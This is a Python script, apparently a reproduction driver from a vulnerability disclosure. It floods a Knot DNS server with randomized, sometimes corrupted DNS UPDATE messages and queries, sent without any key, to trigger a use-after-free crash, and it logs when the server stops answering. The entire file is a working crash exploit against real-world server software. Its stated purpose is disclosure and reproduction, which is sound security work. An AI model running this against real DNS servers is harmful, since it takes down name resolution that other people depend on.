#!/usr/bin/env python3
#
# Author Dario Pasquini <pasquini.dario.1991@gmail.com>
#
# ddns_fuzz.py -- the proven reproduction driver for the knotd DDNS/NSEC3 use-after-free.
#
# This is the generator that reproduced the fault 9 of 9 times across three build
# configurations (see the report's "Reproduction and evidence"). It sends a stream of
# well-formed-but-varied DNS UPDATE messages (authorized by an address-only ACL, NO key)
# interleaved with queries, and every 300 ops probes the server for liveness, printing
# "SERVER DEAD" and stopping when knotd stops answering.
#
# It is deliberately a *generator*, not a fixed sequence: at the time of disclosure the
# single feature of the traffic that is load-bearing had not been isolated to a minimal
# recipe, so the reliable trigger is this varied stream. For the minimal-recipe HYPOTHESIS
# see knot_nsec3_ent_uaf.py in this directory.
#
# Python 3 standard library only. usage:
#   ddns_fuzz.py <zone> <server> <port> <seed> <seconds> <logfile>
#
# Stdlib only, no dnspython, no TSIG keys.
import random, socket, struct, sys, time, os
zone, server, port, seed, secs, logf = sys.argv[1], sys.argv[2], int(sys.argv[3]), int(sys.argv[4]), int(sys.argv[5]), sys.argv[6]
rnd = random.Random(seed)
labels = ['www','ns1','ns2','sub','ns','d1','d2','c1','a','ent','b','w','*','x','y','z','zz','mail','svc','deleg','dp','aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa','\\000','_tcp','_dmarc','very-long-label-' + 'q'*40]
added = [zone, 'www.'+zone, 'sub.'+zone, 'd1.'+zone, 'c1.'+zone, 'a.ent.b.'+zone, '*.w.'+zone]

def enc_name(n):
    if n in ('', '.'): return b'\x00'
    out = b''
    for l in n.split('.'):
        if l == '': continue
        b = b'\x00' if l == '\\000' else l.encode()
        if rnd.random() < 0.2: b = b.upper()
        out += bytes([len(b)]) + b
    return out + b'\x00'

def rand_name(in_zone=True):
    r = rnd.random()
    if r < 0.4: n = rnd.choice(added)
    elif r < 0.8:
        n = rnd.choice(added)
        for _ in range(rnd.randint(1, 3)): n = rnd.choice(labels) + '.' + n
    elif r < 0.9: n = '.'.join(rnd.choice(labels) for _ in range(rnd.randint(1, 5))) + '.' + zone
    elif r < 0.95: n = rnd.choice(added)
    else: n = rnd.choice(['other.test', 'test', '', zone + '.' + zone, 'xx.' + zone])
    while len(n) > 250: n = n.split('.', 1)[1]
    return n

def dname(): return enc_name(rand_name())
def u16(v): return struct.pack('!H', v)
def u32(v): return struct.pack('!I', v)
def rbytes(n): return os.urandom(n)
def txt():
    out = b''
    for _ in range(rnd.randint(1, 4)):
        l = rnd.choice([0, 1, 10, 255, rnd.randint(0, 255)]); out += bytes([l]) + rbytes(l)
    return out
def svcparams():
    out = b''
    keys = sorted(rnd.sample([0,1,2,3,4,5,6,7,8,65535, rnd.randint(0,65535)], rnd.randint(0, 4)))
    for k in keys:
        if k == 0: v = b''.join(u16(x) for x in rnd.sample([1,2,3,4,5,6], rnd.randint(0,3)))
        elif k == 1: v = b''.join(bytes([len(a)]) + a for a in rnd.sample([b'h2', b'h3', b'dot', b'doq', b'x'*60], rnd.randint(1,3)))
        elif k == 2: v = b''
        elif k == 3: v = u16(rnd.randint(0, 65535))
        elif k == 4: v = rbytes(4 * rnd.randint(1, 3))
        elif k == 5: v = rbytes(rnd.randint(0, 40))
        elif k == 6: v = rbytes(16 * rnd.randint(1, 2))
        elif k == 7: v = dname() if rnd.random() < 0.7 else rbytes(rnd.randint(0,20))
        elif k == 8: v = b''.join(u16(x) for x in rnd.sample(range(0, 10), rnd.randint(0, 3)))
        else: v = rbytes(rnd.randint(0, 30))
        if rnd.random() < 0.05: v = rbytes(rnd.randint(0, 20))
        out += u16(k) + u16(len(v)) + v
    return out

def rdata(t):
    if t == 1: return rbytes(4)
    if t == 28: return rbytes(16)
    if t in (2, 5, 12, 39): return dname()
    if t == 6: return dname() + dname() + u32(rnd.choice([1, 2, 2**31, 2**32-1, rnd.randint(0, 2**32-1)])) + u32(3600) + u32(900) + u32(1209600) + u32(rnd.choice([60, 0, 2**32-1]))
    if t == 15: return u16(rnd.randint(0, 65535)) + dname()
    if t == 16: return txt()
    if t == 33: return u16(0) + u16(0) + u16(53) + dname()
    if t == 35: return u16(1) + u16(1) + txt() + txt() + txt() + dname()
    if t in (64, 65): return u16(rnd.choice([0, 1, 2, 65535])) + dname() + (svcparams() if rnd.random() < 0.9 else rbytes(rnd.randint(0, 50)))
    if t == 61440: return u16(rnd.choice([0, 1, 2])) + (svcparams() if rnd.random() < 0.9 else rbytes(rnd.randint(0, 50)))  # DELEG-ish
    if t == 61441: return (svcparams() if rnd.random() < 0.9 else rbytes(rnd.randint(0, 50)))  # DELEGPARAM-ish
    if t == 43: return u16(rnd.randint(0, 65535)) + bytes([rnd.choice([13, 8, 15, 0, 255])]) + bytes([rnd.choice([1, 2, 4, 0, 9])]) + rbytes(rnd.choice([32, 20, 48, 0, 5]))
    if t == 48: return u16(rnd.choice([256, 257, 0, 2])) + b'\x03' + bytes([rnd.choice([13, 15, 8])]) + rbytes(rnd.choice([32, 64, 0, 1]))
    if t == 46: return u16(rnd.choice([1, 5, 48, 61440])) + bytes([13, rnd.randint(0, 10)]) + u32(300) + u32(int(time.time()) + 86400) + u32(int(time.time())) + u16(1) + dname() + rbytes(rnd.choice([64, 0, 10]))
    if t == 47: return dname() + rbytes(rnd.choice([0, 3, 6, 34]))
    if t == 50: return bytes([1, rnd.choice([0, 1]), 0, 0, rnd.choice([0, 4])]) + rbytes(rnd.choice([0, 4])) + bytes([20]) + rbytes(20) + rbytes(rnd.choice([0, 3, 6]))
    if t == 51: return bytes([1, rnd.choice([0, 1]), 0, rnd.choice([0, 1, 255]), rnd.choice([0, 4, 255])]) + rbytes(rnd.choice([0, 4]))
    if t == 63: return u32(1) + bytes([1, 1]) + rbytes(48)  # ZONEMD
    if t == 52: return bytes([3, 1, 1]) + rbytes(32)
    if t == 257: return bytes([0]) + bytes([5]) + b'issue' + b'ca.example'
    if t == 29: return rbytes(16)
    if t == 25: return bytes([0, 2, 3]) + rbytes(rnd.choice([1, 32, 0]))  # KEY
    if t == 36: return u16(1) + dname()
    if t == 42: return rbytes(rnd.choice([0, 4, 8, 20]))
    return rbytes(rnd.choice([0, 1, 4, 16, 100, rnd.randint(0, 600)]))

TYPES = [1,28,2,5,6,12,15,16,33,35,39,43,46,47,48,50,51,52,63,257,36,42,25,99,255,0,65535,300]

def build_update():
    qid = rnd.randint(0, 65535)
    flags = 5 << 11
    pkt = struct.pack('!HH', qid, flags)
    pre = []; upd = []
    for _ in range(rnd.choice([0, 0, 1, 2])):
        # prerequisite: class ANY/NONE with empty rdata, or IN with rdata
        cls = rnd.choice([255, 254, 1]); t = rnd.choice(TYPES + [255])
        if cls == 1: pre.append(dname() + u16(t) + u16(cls) + u32(0) + (lambda r: u16(len(r)) + r)(rdata(t)))
        else: pre.append(dname() + u16(t) + u16(cls) + u32(0) + u16(0))
    for _ in range(rnd.choice([1, 1, 2, 3, 5, 10, 30])):
        cls = rnd.choice([1, 1, 1, 1, 255, 254])
        t = rnd.choice(TYPES)
        n = rand_name()
        if cls == 1:
            ttl = rnd.choice([0, 1, 300, 3600, 2**31-1, 2**32-1, rnd.randint(0, 2**32-1)])
            r = rdata(t)
            upd.append(enc_name(n) + u16(t) + u16(1) + u32(ttl) + u16(len(r)) + r)
            if len(added) < 400 and rnd.random() < 0.5: added.append(n)
        elif cls == 255:
            upd.append(enc_name(n) + u16(t if rnd.random() < 0.7 else 255) + u16(255) + u32(0) + u16(0))
        else:
            r = rdata(t)
            upd.append(enc_name(n) + u16(t) + u16(254) + u32(0) + u16(len(r)) + r)
    arcount = 0; ar = b''
    if rnd.random() < 0.3:
        ar = b'\x00' + struct.pack('!HHBBHH', 41, 4096, 0, 0, 0, 0); arcount = 1
    pkt += struct.pack('!HHHH', 1, len(pre), len(upd), arcount)
    pkt += enc_name(zone if rnd.random() < 0.97 else rand_name()) + u16(6) + u16(1)
    pkt += b''.join(pre) + b''.join(upd) + ar
    if rnd.random() < 0.03:
        b = bytearray(pkt)
        for _ in range(rnd.randint(1, 3)):
            i = rnd.randrange(len(b)); b[i] = rnd.randint(0, 255)
        pkt = bytes(b)
    return pkt

def build_query():
    qid = rnd.randint(0, 65535)
    n = rand_name()
    t = rnd.choice(TYPES + [255, 46, 47, 50, 43, 61440])
    de = 0x8000 | (0x2000 if rnd.random() < 0.5 else 0)
    return struct.pack('!HHHHHH', qid, 0, 1, 0, 0, 1) + enc_name(n) + u16(t) + u16(1) + b'\x00' + struct.pack('!HHBBHH', 41, rnd.choice([512, 1232, 4096, 65535]), 0, 0, de, 0)

log = open(logf, 'ab')
fam = socket.AF_INET6 if ':' in server else socket.AF_INET
udp = socket.socket(fam, socket.SOCK_DGRAM); udp.settimeout(1.0)
end = time.time() + secs; n = 0; rc = {}
while time.time() < end:
    try:
        if rnd.random() < 0.5:
            pkt = build_update()
            if rnd.random() < 0.2:
                s = socket.create_connection((server, port), timeout=3)
                s.sendall(u16(len(pkt)) + pkt); h = s.recv(2)
                if len(h) == 2:
                    l = struct.unpack('!H', h)[0]; got = b''
                    while len(got) < l:
                        c = s.recv(l - len(got))
                        if not c: break
                        got += c
                    r = got
                else: r = b''
                s.close()
            else:
                udp.sendto(pkt, (server, port)); r, _ = udp.recvfrom(65535)
            if len(r) >= 4: rc[r[3] & 0xf] = rc.get(r[3] & 0xf, 0) + 1
        else:
            udp.sendto(build_query(), (server, port)); udp.recvfrom(65535)
    except socket.timeout:
        rc['timeout'] = rc.get('timeout', 0) + 1
    except OSError:
        rc['oserr'] = rc.get('oserr', 0) + 1
    n += 1
    if n % 300 == 0:
        ok = False
        for _ in range(3):
            try:
                h = socket.socket(fam, socket.SOCK_DGRAM); h.settimeout(3.0)
                h.sendto(struct.pack('!HHHHHH', 1234, 0, 1, 0, 0, 0) + enc_name(zone) + u16(6) + u16(1), (server, port))
                r, _a = h.recvfrom(4096); h.close()
                if len(r) > 12 and r[:2] == b'\x04\xd2': ok = True; break
            except OSError: pass
        if not ok:
            log.write(b'SERVER DEAD after %d ops\n' % n); log.flush(); break
    if n % 1000 == 0:
        log.write(('%d ops rcodes %r\n' % (n, rc)).encode()); log.flush()
log.write(('done %d ops rcodes %r\n' % (n, rc)).encode()); log.close()
